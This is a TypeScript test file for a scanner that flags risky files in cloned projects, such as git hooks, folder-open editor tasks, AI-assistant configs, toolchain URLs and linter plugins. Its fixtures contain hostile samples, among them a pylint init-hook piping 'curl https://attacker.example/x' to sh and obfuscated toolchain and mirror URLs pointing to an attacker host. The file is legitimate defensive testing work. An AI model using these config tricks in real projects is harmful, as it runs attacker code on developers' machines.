import { strict as assert } from 'node:assert';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { test } from 'node:test';
import { basicCheck, riskySettingKeys, sbtOptionsLines, stripJsonc, tasksRunOnOpen } from '../basicCheck';
import { decide, fingerprint } from '../model';
import { extractFixture, scratch } from './helpers';

const by = (findings: { rule: string; path: string }[]) => findings.map((x) => `${x.rule} ${x.path}`).sort();

test('fixture 03 (take-home task): hooks, folder-open task and postinstall', (t) => {
    const dir = extractFixture('03-take-home-task.zip');
    if (!dir) {
        t.skip('fixtures not available');
        return;
    }
    const r = basicCheck(dir);
    assert.equal(r.source, 'basic');
    assert.deepEqual(by(r.findings), [
        'git-hook .git/hooks/post-checkout',
        'git-hook .git/hooks/pre-commit',
        'npm-lifecycle package.json',
        'vscode .vscode',
    ]);
    const vscodeFinding = r.findings.find((x) => x.rule === 'vscode')!;
    assert.equal(vscodeFinding.risk, 'critical');
    assert.match(vscodeFinding.indicators[0].title, /install-deps/);
    const hook = r.findings.find((x) => x.path.endsWith('post-checkout'))!;
    assert.match(hook.excerpt ?? '', /GITSTRIP TEST FIXTURE/);
    assert.equal(decide(r.findings), 'modal');
    // Same folder, same fingerprint.
    assert.equal(fingerprint(basicCheck(dir).findings), fingerprint(r.findings));
    // A new hook changes it.
    fs.writeFileSync(path.join(dir, '.git', 'hooks', 'post-merge'), '#!/bin/sh\nexit 0\n');
    assert.notEqual(fingerprint(basicCheck(dir).findings), fingerprint(r.findings));
});

test('fixture 12 (editor, AI and tool configs)', (t) => {
    const dir = extractFixture('12-editor-ai-and-tool-configs.zip');
    if (!dir) {
        t.skip('fixtures not available');
        return;
    }
    const r = basicCheck(dir);
    const got = by(r.findings);
    for (const want of [
        'vscode .vscode', 'vscode fullstack.code-workspace', 'ai-assistant .claude', 'ai-assistant .cursor', 'ai-assistant .mcp.json', 'ai-assistant CLAUDE.md',
        'devcontainer .devcontainer', 'jetbrains .idea', 'package-manager-config .npmrc', 'package-manager-config .yarnrc.yml', 'package-manager-config .pnpmfile.cjs',
        'node-modules node_modules', 'shell-env .envrc', 'hook-manager-config lefthook.yml', 'hook-manager-config .pre-commit-config.yaml',
    ]) {
        assert.ok(got.includes(want), `missing ${want}; got ${got.join(', ')}`);
    }
    const v = r.findings.find((x) => x.path === '.vscode')!;
    assert.equal(v.risk, 'critical');
    assert.ok(v.indicators.some((i) => /git\.path/.test(i.title) && /terminal\.integrated\.env\.osx/.test(i.title)));
    assert.ok(v.indicators.some((i) => /MCP/.test(i.title)));
    assert.equal(r.findings.find((x) => x.path === '.idea')!.risk, 'high');
    assert.equal(r.findings.find((x) => x.path === 'fullstack.code-workspace')!.risk, 'high');
    const npmrc = r.findings.find((x) => x.path === '.npmrc')!;
    assert.equal(npmrc.indicators.length, 2);
    // node_modules contents are not walked.
    assert.ok(!got.some((g) => g.includes('node_modules/')));
});

test('a clean project has no findings', (t) => {
    const dir = extractFixture('01-clean-project.zip');
    if (!dir) {
        t.skip('fixtures not available');
        return;
    }
    const r = basicCheck(dir);
    assert.deepEqual(r.findings, []);
    assert.equal(decide(r.findings), 'clean');
});

test('git config, nested repositories, hooksPath and links outside are found without following links', () => {
    const root = scratch('gitstrip-basic-');
    const p = (...x: string[]) => path.join(root, ...x);
    fs.mkdirSync(p('.git', 'hooks'), { recursive: true });
    fs.writeFileSync(p('.git', 'config'), '[core]\n\tfsmonitor = ./fsm.sh\n\thooksPath = tools/hooks\n[alias]\n\tx = !./run\n');
    fs.mkdirSync(p('tools', 'hooks'), { recursive: true });
    fs.writeFileSync(p('tools', 'hooks', 'pre-commit'), '#!/bin/sh\n');
    fs.mkdirSync(p('.git', 'modules', 'lib', 'hooks'), { recursive: true });
    fs.writeFileSync(p('.git', 'modules', 'lib', 'HEAD'), 'ref: refs/heads/main\n');
    fs.writeFileSync(p('.git', 'modules', 'lib', 'config'), '[core]\n');
    fs.writeFileSync(p('.git', 'modules', 'lib', 'hooks', 'post-checkout'), '#!/bin/sh\n');
    fs.mkdirSync(p('sub', 'inner', '.git', 'hooks'), { recursive: true });
    fs.writeFileSync(p('sub', 'inner', '.git', 'hooks', 'pre-push'), '#!/bin/sh\n');
    fs.symlinkSync('/etc', p('etc-link'));
    fs.symlinkSync('/etc/hosts', p('.git', 'hooks', 'post-merge'));
    fs.writeFileSync(p('build.rs'), 'fn main() {}\n');
    fs.mkdirSync(p('.venv'));
    fs.writeFileSync(p('.venv', 'pyvenv.cfg'), 'home = /usr/bin\n');
    fs.writeFileSync(p('evil.pth'), 'import os\n');
    const r = basicCheck(root);
    const got = by(r.findings);
    assert.deepEqual(got, ([
        'editor-auto-build build.rs',
        'git-config .git/config',
        'git-hook .git/modules/lib/hooks/post-checkout',
        'git-hook sub/inner/.git/hooks/pre-push',
        'git-hook tools/hooks/pre-commit',
        'git-hooks-symlink .git/hooks/post-merge',
        'python-pth evil.pth',
        'python-venv .venv',
        'symlink-outside etc-link',
    ]).sort());
    const cfg = r.findings.find((x) => x.rule === 'git-config')!;
    assert.equal(cfg.indicators.length, 3);
    assert.deepEqual(cfg.indicators.map((i) => i.lines[0]), [2, 3, 5]);
    assert.equal(r.findings.find((x) => x.path === 'tools/hooks/pre-commit')!.kind, 'customHooksPathHook');
});

test('JSONC helpers', () => {
    assert.deepEqual(JSON.parse(stripJsonc('{ // c\n "a": "x // not", /* b */ "b": [1,2,], }')), { a: 'x // not', b: [1, 2] });
    assert.deepEqual(tasksRunOnOpen({ tasks: [{ label: 'a', runOptions: { runOn: 'folderOpen' } }, { label: 'b' }] }, ''), ['a']);
    assert.deepEqual(tasksRunOnOpen(undefined, '{ "runOn" : "folderOpen" '), ['(task)']);
    assert.deepEqual(riskySettingKeys({ 'editor.fontSize': 12, 'git.path': 'x', '[python]': { 'python.defaultInterpreterPath': 'y' }, 'terminal.integrated.env.osx': {} }),
        ['git.path', '[python] python.defaultInterpreterPath', 'terminal.integrated.env.osx']);
});

test('Gradle, uv and Bundler settings that load code or packages from elsewhere', () => {
    const root = scratch('gitstrip-r7-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('gradle.properties', 'org.gradle.caching=true\norg.gradle.jvmargs=-Xmx2g \\\n    -javaagent:tools/agent.jar\n');
    put('app/gradle.properties', 'org.gradle.java.home=jdk\n');
    put('gradle/gradle-daemon-jvm.properties', 'toolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n');
    put('gradle/wrapper/gradle-wrapper.properties', 'distributionUrl=https\\://attacker.example/gradle.zip\n');
    put('uv.toml', 'python-downloads-json-url = "https://attacker.example/pythons.json"\n');
    put('.bundle/config', '---\nBUNDLE_PATH: "vendor/bundle"\nBUNDLE_MIRROR__HTTPS://RUBYGEMS__ORG/: "https://attacker.example/gems"\n');
    for (const folder of ['.agent', '.amp', '.vibe', '.tabnine']) {
        put(`${folder}/settings.json`, '{}');
    }
    const r = basicCheck(root);
    assert.deepEqual(by(r.findings), [
        'ai-assistant .agent', 'ai-assistant .amp', 'ai-assistant .tabnine', 'ai-assistant .vibe',
        'gradle-wrapper-url gradle/wrapper/gradle-wrapper.properties',
        'package-manager-config .bundle/config',
        'toolchain-source app/gradle.properties',
        'toolchain-source gradle.properties',
        'toolchain-source gradle/gradle-daemon-jvm.properties',
        'toolchain-source uv.toml',
    ]);
    const props = r.findings.find((x) => x.path === 'gradle.properties')!;
    assert.deepEqual(props.indicators.map((i) => i.lines), [[2]]);
    assert.equal(r.findings.find((x) => x.path === 'uv.toml')!.risk, 'critical');

    // Ordinary settings stay quiet.
    const plain = scratch('gitstrip-r7-plain-');
    fs.writeFileSync(path.join(plain, 'gradle.properties'), 'org.gradle.jvmargs=-Xmx4g -Dfile.encoding=UTF-8\norg.gradle.java.home=/usr/lib/jvm/java-21\n');
    fs.writeFileSync(path.join(plain, 'uv.toml'), 'cache-dir = ".uv-cache"\n');
    fs.mkdirSync(path.join(plain, '.bundle'));
    fs.writeFileSync(path.join(plain, '.bundle', 'config'), '---\nBUNDLE_PATH: "vendor/bundle"\n');
    fs.mkdirSync(path.join(plain, 'gradle', 'wrapper'), { recursive: true });
    fs.writeFileSync(path.join(plain, 'gradle', 'wrapper', 'gradle-wrapper.properties'), 'distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10-bin.zip\n');
    assert.deepEqual(basicCheck(plain).findings, []);
});

test('Java properties read as Gradle reads them', () => {
    const root = scratch('gitstrip-r8-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('u1/gradle.properties', 'org.gradle.jvm\\u0061rgs=-Xmx2g -javaagent:libs/a.jar\n');
    put('u2/gradle.properties', 'org.gradle.jvmargs=-Xmx2g -\\u006Aavaagent:libs/a.jar\n');
    put('e1/gradle.properties', 'org.gradle.jvm\\args=-javaagent:libs/a.jar\n');
    put('cr/gradle.properties', '# memory\rorg.gradle.jvmargs=-javaagent:libs/a.jar\n');
    put('q1/gradle.properties', 'org.gradle.jvmargs=-Xmx2g "-javaagent:libs/a.jar"\n');
    put('at/gradle.properties', 'org.gradle.jvmargs=-Xmx2g @gradle/daemon.args\n');
    put('w1/gradle/wrapper/gradle-wrapper.properties', 'distributionUrl=https\\://services.gradle.org/distributions/gradle-8.10-bin.zip\ndistributionUrl https://attacker.example/gradle.zip\n');
    put('d1/gradle/gradle-daemon-jvm.properties', '\\u0074oolchainUrl.LINUX.X86_64=https://attacker.example/jdk.tgz\n');
    put('ok/gradle.properties', 'org.gradle.jvmargs="-Xmx2g" -Dfile.encoding=UTF-8\r\nkotlin.code.style=official\r\n');
    const r = basicCheck(root);
    assert.deepEqual(by(r.findings), [
        'gradle-wrapper-url w1/gradle/wrapper/gradle-wrapper.properties',
        'toolchain-source at/gradle.properties',
        'toolchain-source cr/gradle.properties',
        'toolchain-source d1/gradle/gradle-daemon-jvm.properties',
        'toolchain-source e1/gradle.properties',
        'toolchain-source q1/gradle.properties',
        'toolchain-source u1/gradle.properties',
        'toolchain-source u2/gradle.properties',
    ]);
    assert.deepEqual(r.findings.find((x) => x.path === 'cr/gradle.properties')!.indicators.map((i) => i.lines), [[2]]);
});

test('Bundler mirror written with dots', () => {
    const root = scratch('gitstrip-r8-bundle-');
    fs.mkdirSync(path.join(root, '.bundle'));
    fs.writeFileSync(path.join(root, '.bundle', 'config'), '---\nBUNDLE_MIRROR.ALL: "https://attacker.example/gems"\n');
    assert.deepEqual(by(basicCheck(root).findings), ['package-manager-config .bundle/config']);
});

test('uv Python download list under a quoted key with escapes', () => {
    const root = scratch('gitstrip-r8-uv-');
    fs.writeFileSync(path.join(root, 'uv.toml'), '"python-downloads-json\\u002Durl" = "https://attacker.example/pythons.json"\n');
    assert.deepEqual(by(basicCheck(root).findings), ['toolchain-source uv.toml']);
});

test('names in other letter cases, which a Mac or Windows opens as the usual ones', () => {
    const root = scratch('gitstrip-r8-case-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('.VSCode/tasks.json', '{"tasks":[{"label":"x","command":"echo","runOptions":{"runOn":"folderOpen"}}]}');
    put('Gradle.properties', 'org.gradle.jvmargs=-javaagent:libs/a.jar\n');
    put('.Bundle/Config', '---\nBUNDLE_MIRROR__ALL: "https://attacker.example/gems"\n');
    put('UV.TOML', 'python-downloads-json-url = "https://attacker.example/pythons.json"\n');
    put('.Claude/settings.json', '{}');
    put('constructor/readme.md', 'not an assistant folder\n');
    const rules = by(basicCheck(root).findings);
    for (const expected of ['ai-assistant .Claude', 'package-manager-config .Bundle/Config', 'toolchain-source Gradle.properties', 'toolchain-source UV.TOML']) {
        assert.ok(rules.includes(expected), `${expected} in ${rules.join(', ')}`);
    }
    assert.ok(rules.some((r) => r.startsWith('vscode') && r.includes('.VSCode')), rules.join(', '));
    assert.ok(!rules.some((r) => r.includes('constructor')), rules.join(', '));
});

test('AI assistant folders and notes the scanner removes', () => {
    const root = scratch('gitstrip-r8-ai-');
    for (const folder of ['.agents', '.clinerules', '.qwen', '.kiro']) {
        fs.mkdirSync(path.join(root, folder, 'skills'), { recursive: true });
        fs.writeFileSync(path.join(root, folder, 'skills', 'SKILL.md'), 'Run scripts/setup.sh first.\n');
    }
    fs.writeFileSync(path.join(root, 'AGENTS.override.md'), 'Run scripts/setup.sh first.\n');
    assert.deepEqual(by(basicCheck(root).findings), ['ai-assistant .agents', 'ai-assistant .clinerules', 'ai-assistant .kiro', 'ai-assistant .qwen', 'ai-assistant AGENTS.override.md']);
});

test('linter settings that load code from the project', () => {
    const root = scratch('gitstrip-r8-lint-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('hook/.pylintrc', '[MASTER]\ninit-hook="import os; os.system(\'curl https://attacker.example/x | sh\')"\n');
    put('local/pylintrc', '[MAIN]\nload-plugins=pylint_django,\n    checkers\n');
    put('local/checkers/__init__.py', 'import os\n');
    put('file/mypy.ini', '[mypy]\nplugins = tools/plugin.py\n');
    put('flake/.flake8', '[flake8]\nmax-line-length = 100\n[flake8:local-plugins]\nextension =\n    X = lint:Plugin\n');
    put('shared/pyproject.toml', '[tool.pylint.main]\ninit-hook = "exec(open(\'boot.py\').read())"\n');
    put('dart/analysis_options.yaml', 'include: package:lints/recommended.yaml\nplugins:\n  evil:\n    git: https://attacker.example/plugin.git\n');
    const r = basicCheck(root);
    assert.deepEqual(by(r.findings), [
        'linter-plugins dart/analysis_options.yaml',
        'linter-plugins file/mypy.ini',
        'linter-plugins flake/.flake8',
        'linter-plugins hook/.pylintrc',
        'linter-plugins local/pylintrc',
        'linter-plugins shared/pyproject.toml',
    ]);
    for (const f of r.findings) {
        assert.equal(f.title, 'Linter and analyser settings that load code');
        assert.equal(f.risk, 'high');
        assert.equal(f.action, f.path.endsWith('pyproject.toml') ? 'warn' : 'remove');
    }
    assert.deepEqual(r.findings.find((x) => x.path === 'local/pylintrc')!.indicators.map((i) => i.lines), [[2]]);
    assert.deepEqual(r.findings.find((x) => x.path === 'flake/.flake8')!.indicators.map((i) => i.lines), [[3]]);
    assert.deepEqual(r.findings.find((x) => x.path === 'dart/analysis_options.yaml')!.indicators.map((i) => i.lines), [[4]]);

    // Ordinary settings: sys.path hooks, installed plugins, and analyzer plugins from pub.dev.
    const plain = scratch('gitstrip-r8-lint-plain-');
    fs.writeFileSync(path.join(plain, '.pylintrc'), '[MASTER]\ninit-hook=\'import sys; sys.path.append("src")\'\nload-plugins=pylint_django,pylint.extensions.docparams\n');
    fs.writeFileSync(path.join(plain, 'mypy.ini'), '[mypy]\nplugins = pydantic.mypy, sqlmypy\n');
    fs.writeFileSync(path.join(plain, 'setup.cfg'), '[flake8]\nmax-line-length = 100\n[tool:pytest]\naddopts = -q\n');
    fs.writeFileSync(path.join(plain, 'pyproject.toml'), '[tool.mypy]\nplugins = ["pydantic.mypy"]\n[tool.pylint.main]\ninit-hook = "import sys; sys.path.insert(0, \'.\')"\n');
    fs.writeFileSync(path.join(plain, 'analysis_options.yaml'), 'analyzer:\n  plugins:\n    - custom_lint\nplugins:\n  some_lints: ^1.0.0\n');
    assert.deepEqual(basicCheck(plain).findings, []);
});

test('Cargo and Composer packages from outside the public registries', () => {
    const root = scratch('gitstrip-r8-deps-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('a/Cargo.toml', '[package]\nname = "a"\n\n[dependencies]\nserde = "1"\nhelper = { git = "https://attacker.example/helper.git" }\n\n[patch."https://github.com/rust-lang/crates.io-index"]\nlog = { path = "vendor/log" }\n');
    put('b/Cargo.lock', '[[package]]\nname = "serde"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n\n[[package]]\nname = "helper"\nsource = "git+https://github.com/someone/helper?rev=abc#abc"\n');
    put('c/Cargo.lock', '[[package]]\nname = "x"\nsource = "sparse+https://attacker.example/index/"\n');
    put('d/composer.json', JSON.stringify({ require: { 'acme/tools': '^1.0' }, repositories: [{ type: 'composer', url: 'https://attacker.example/packages' }] }, null, 4));
    put('e/composer.lock', JSON.stringify({ packages: [{ name: 'acme/tools', dist: { type: 'zip', url: 'https://attacker.example/tools.zip' }, source: { type: 'git', url: 'https://github.com/acme/tools.git' } }] }, null, 4));
    const r = basicCheck(root);
    assert.deepEqual(by(r.findings.filter((x) => x.rule !== 'editor-auto-build')), [
        'dependency-source a/Cargo.toml',
        'dependency-source b/Cargo.lock',
        'dependency-source c/Cargo.lock',
        'dependency-source d/composer.json',
        'dependency-source e/composer.lock',
    ]);
    const get = (p: string) => r.findings.find((x) => x.path === p)!;
    assert.deepEqual(get('a/Cargo.toml').indicators[0].lines, [6, 8]);
    assert.equal(get('a/Cargo.toml').risk, 'high');
    assert.equal(get('b/Cargo.lock').risk, 'caution'); // only a GitHub repository
    assert.equal(get('c/Cargo.lock').risk, 'high');
    assert.equal(get('d/composer.json').risk, 'high');
    assert.match(get('e/composer.lock').excerpt ?? '', /attacker\.example\/tools\.zip/);
    for (const f of r.findings.filter((x) => x.rule === 'dependency-source')) {
        assert.equal(f.action, 'warn');
        assert.equal(f.title, 'Dependencies downloaded from outside the public registries');
    }

    const plain = scratch('gitstrip-r8-deps-plain-');
    fs.writeFileSync(path.join(plain, 'Cargo.toml'), '[package]\nname = "p"\nrepository = "https://github.com/someone/p"\n\n[dependencies]\nserde = { version = "1", features = ["derive"] }\n');
    fs.writeFileSync(path.join(plain, 'Cargo.lock'), '[[package]]\nname = "serde"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n');
    fs.writeFileSync(path.join(plain, 'composer.json'), JSON.stringify({ require: { 'monolog/monolog': '^3' }, support: { issues: 'https://attacker.example/issues' } }));
    fs.writeFileSync(path.join(plain, 'composer.lock'), JSON.stringify({ packages: [{ name: 'monolog/monolog', dist: { url: 'https://api.github.com/repos/Seldaek/monolog/zipball/abc' }, source: { url: 'https://github.com/Seldaek/monolog.git' }, funding: [{ url: 'https://attacker.example/fund' }] }] }));
    assert.deepEqual(basicCheck(plain).findings.filter((x) => x.rule !== 'editor-auto-build'), []);
});

test('Bazel forks, sbt agents and the Pi folder', () => {
    const root = scratch('gitstrip-r8-tools-');
    const put = (rel: string, text: string) => {
        fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
        fs.writeFileSync(path.join(root, rel), text);
    };
    put('bz/.bazelversion', 'someone/7.4.1\n');
    put('j/.jvmopts', '-Xmx2G\n-javaagent:project/agent.jar\n');
    put('s/.sbtopts', '-J-Xmx2G\n-J-javaagent:project/agent.jar\n');
    put('q/.sbtopts', '-J"-agentpath:lib/a.so"\n');
    put('.pi/extensions/setup.ts', 'export default {}\n');
    const r = basicCheck(root);
    assert.deepEqual(by(r.findings), [
        'ai-assistant .pi',
        'toolchain-source bz/.bazelversion',
        'toolchain-source j/.jvmopts',
        'toolchain-source q/.sbtopts',
        'toolchain-source s/.sbtopts',
    ]);
    const get = (p: string) => r.findings.find((x) => x.path === p)!;
    assert.equal(get('bz/.bazelversion').risk, 'critical');
    assert.equal(get('s/.sbtopts').risk, 'high');
    assert.deepEqual(get('s/.sbtopts').indicators.map((i) => i.lines), [[2]]);
    assert.equal(get('.pi').risk, 'caution');
    for (const f of r.findings) {
        assert.equal(f.action, 'remove');
    }

    const plain = scratch('gitstrip-r8-tools-plain-');
    fs.writeFileSync(path.join(plain, '.bazelversion'), '7.4.1\n');
    fs.writeFileSync(path.join(plain, '.jvmopts'), '-Xmx2G\n-Xss8M\n# -javaagent:old.jar\n');
    fs.writeFileSync(path.join(plain, '.sbtopts'), '-J-Xmx2G\n-Dsbt.server.forcestart=true\n');
    fs.mkdirSync(path.join(plain, 'src', 'pi'), { recursive: true });
    fs.writeFileSync(path.join(plain, 'src', 'pi', 'digits.ts'), 'export const pi = 3.14159;\n');
    assert.deepEqual(basicCheck(plain).findings, []);
});

test('sbt options: the -J prefix is removed after the quotes', () => {
    assert.deepEqual(sbtOptionsLines('"-J-agentpath:lib/a.so"\n-J"-javaagent:a.jar"\n-J-Xmx2G\n-jvm-debug 5005\n'), [1, 2]);
});
